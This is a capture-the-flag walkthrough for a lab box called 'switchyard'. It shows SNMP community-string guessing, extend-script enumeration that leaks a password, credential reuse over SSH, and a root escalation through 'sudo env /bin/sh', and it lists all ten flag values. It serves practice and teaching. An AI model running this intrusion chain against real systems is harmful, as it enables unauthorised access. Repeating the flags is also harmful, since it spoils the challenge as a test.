# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container --
SNMP queries through a real `snmpget`/`snmpwalk` toolchain, the SSH
foothold, and the `sudo env` privesc all actually executed, not
theorized. No flag below was read off disk as a shortcut.

## Before you start

```bash
cd docker
docker build -t fl-switchyard -f Dockerfile ..
docker run -d -e CTF_SECRET=<any-string> -p 161:161/udp -p 22:22 fl-switchyard
```

SNMP is UDP. `snmpget`/`snmpwalk` (Debian/Alpine package `snmp` /
`net-snmp-tools`) need to reach the container's network namespace
directly -- if you're not testing from the same host/network as the
container, run your SNMP tools from a helper container sharing its
network namespace (`docker run --network container:<target> ...`).

## Flag 1 -- the community string

The factory default (`public`) doesn't work, confirming it's been
changed. A short brute force against a handful of shipping/ops-themed
guesses finds it:

```
$ snmpget -v2c -c fleetops -t 1 127.0.0.1 1.3.6.1.2.1.1.1.0
SNMPv2-MIB::sysDescr.0 = STRING: Fathomline Shipping -- Switchyard
Management Agent (core switch stack). HLC{1b80b79268}
```

Community string: `fleetops`. Flag 1 is right there in `sysDescr`.

## Flag 2 -- sysContact

```
$ snmpwalk -v2c -c fleetops 127.0.0.1 1.3.6.1.2.1.1
...
SNMPv2-MIB::sysContact.0 = STRING: Fathomline NetOps
<netops@fathomline.example> -- HLC{a6c6aca9a5}
```

## Flag 3 -- sysLocation

Same walk, a few lines down:

```
SNMPv2-MIB::sysLocation.0 = STRING: Shoreside Switchyard, Rack 4 --
unlisted switches reachable via this agent's own extend scripts, see
'inventory'. HLC{611deda0c3}
```

That line is also the pointer to the next step: this agent exposes
extend scripts over `NET-SNMP-EXTEND-MIB`.

## Flag 4 -- the "inventory" extend script

```
$ snmpwalk -v2c -c fleetops 127.0.0.1 1.3.6.1.4.1.8072.1.3
NET-SNMP-EXTEND-MIB::nsExtendCommand."backup" = STRING: /opt/switchyard/snmp-extend-backup.sh
NET-SNMP-EXTEND-MIB::nsExtendCommand."inventory" = STRING: /opt/switchyard/snmp-extend-inventory.sh
...
$ snmpget -v2c -c fleetops -Oqv 127.0.0.1 NET-SNMP-EXTEND-MIB::nsExtendOutputFull.\"inventory\"
Fathomline Shipping -- Switchyard Inventory (via NET-SNMP-EXTEND-MIB)
======================================================================
Reachable switches on this agent's management segment:
  core-sw-01 (this agent)
  core-sw-02
  shore-rack-04-sw

Inventory flag: HLC{a97662e71f}
```

## Flag 5 -- the "backup" extend script (+ a leaked credential)

```
$ snmpget -v2c -c fleetops -Oqv 127.0.0.1 NET-SNMP-EXTEND-MIB::nsExtendOutputFull.\"backup\"
# core-sw-01-backup.cfg -- last known-good config backup
# Backup flag: HLC{fbcaef5969}
[management]
account = svc_netops
# TODO: rotate before go-live. Nobody ever did.
password = Fathom-Net2024!
notes = Same account, same password, used for interactive SSH login
        on the switchyard management host itself -- against policy.
```

Flag 5, plus the credential (`svc_netops` / `Fathom-Net2024!`) that
gets you everything else.

## Flags 6 and 7 -- SSH foothold

The leaked credential is reused for interactive SSH, exactly as the
backup note warned:

```
$ ssh svc_netops@<host> -p <ssh_port>   # password: Fathom-Net2024!
$ cat ~/user.txt
HLC{cce7966a9e}
$ cat ~/*.txt
To-do:
- Stop reusing the switchyard password everywhere (yeah, right).
- IT gave me passwordless sudo on 'env' ages ago so I can run the
  monitoring scripts with a clean environment without bugging ops
  for root. Never got around to asking for anything narrower.

Flag 7: HLC{dead2359c0}
```

## Flags 8, 9, 10 -- `sudo env` privesc (GTFOBins)

`sudo -l` confirms the one NOPASSWD entry the notes file hinted at:

```
$ sudo -l
User svc_netops may run the following commands on this host:
    (ALL) NOPASSWD: /usr/bin/env
```

`env` with no arguments beyond a command just execs that command --
GTFOBins' standard root escape for any binary with unrestricted sudo:

```
$ sudo env /bin/sh -c 'id'
uid=0(root) gid=0(root) groups=0(root)

$ sudo env /bin/cat /var/log/switchyard_ops.log
[ops] snmpd extend scripts added for monitoring convenience, never reviewed
[ops] svc_netops password unchanged since the agent was first deployed

Flag 8: HLC{2896a2da32}

$ sudo env /bin/cat /root/decommission_notes.txt
This switchyard agent was supposed to move to the new monitoring
stack two migrations ago. It never did -- which is probably how you
got this far.

Flag 9: HLC{8bff9e8527}

$ sudo env /bin/cat /root/root.txt
HLC{7373e1e5bd}
```

All 10 flags: `HLC{1b80b79268}`, `HLC{a6c6aca9a5}`, `HLC{611deda0c3}`,
`HLC{fbcaef5969}`, `HLC{a97662e71f}`, `HLC{cce7966a9e}`,
`HLC{dead2359c0}`, `HLC{2896a2da32}`, `HLC{8bff9e8527}`,
`HLC{7373e1e5bd}` (values shown are from a local test run with
`CTF_SECRET=testsecret123` -- a real instance's flags will differ,
same technique applies).
